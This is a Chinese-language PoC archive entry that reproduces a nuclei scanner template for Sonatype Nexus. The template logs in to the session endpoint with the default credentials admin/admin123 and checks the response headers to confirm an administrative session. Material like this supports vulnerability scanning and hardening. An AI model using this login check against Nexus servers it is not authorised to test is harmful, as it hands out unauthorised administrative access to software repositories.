---
title: 'nexus-default-login: Nexus Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Nexus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nexus/nexus-default-login.yaml
biupoc_url: https://poc.biu.life/ti/bI-pM0lVEMnPv5AODB1LSOgo6KHTa02Frva7eecYxJ_nN3zxjXxKfVRCeKEdNgV6YOd-f8ii0Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nexus/nexus-default-login.yaml
- https://help.sonatype.com/en/reset-the-admin-password.html
- https://stackoverflow.com/questions/36879595/cant-use-nexus-repository-manager-3-0-default-admin-user
- https://help.sonatype.com/en/users.html
---

# nexus-default-login: Nexus Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bI-pM0lVEMnPv5AODB1LSOgo6KHTa02Frva7eecYxJ_nN3zxjXxKfVRCeKEdNgV6YOd-f8ii0Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nexus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nexus default admin credentials were discovered.

## PoC

```yaml
id: nexus-default-login

info:
  name: Nexus Default Login
  author: pikpikcu
  severity: high
  description: Nexus default admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: nexus,default-login,vuln

http:
  - raw:
      - |
        POST /service/rapture/session HTTP/1.1
        Host: {{Hostname}}
        X-Nexus-UI: true
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        username={{base64(username)}}&password={{base64(password)}}

    payloads:
      username:
        - admin
      password:
        - admin123
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 204

      - type: word
        words:
          - "Server: Nexus"
          - "NXSESSIONID"
        part: header
        condition: and
# digest: 490a00463044022074ee059970b6683104f92fd3c08883662f12aaf511a946516e556ac4ed969e1602201672e7d73f04ff070942ba8d9756b0abb5cba5c1831f1c0b97bfe75ada7021c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nexus-default-login-nexus-default-login.yaml`](../../pocs/2025/2025_nexus-default-login-nexus-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nexus/nexus-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nexus/nexus-default-login.yaml
- https://help.sonatype.com/en/reset-the-admin-password.html
- https://stackoverflow.com/questions/36879595/cant-use-nexus-repository-manager-3-0-default-admin-user
- https://help.sonatype.com/en/users.html
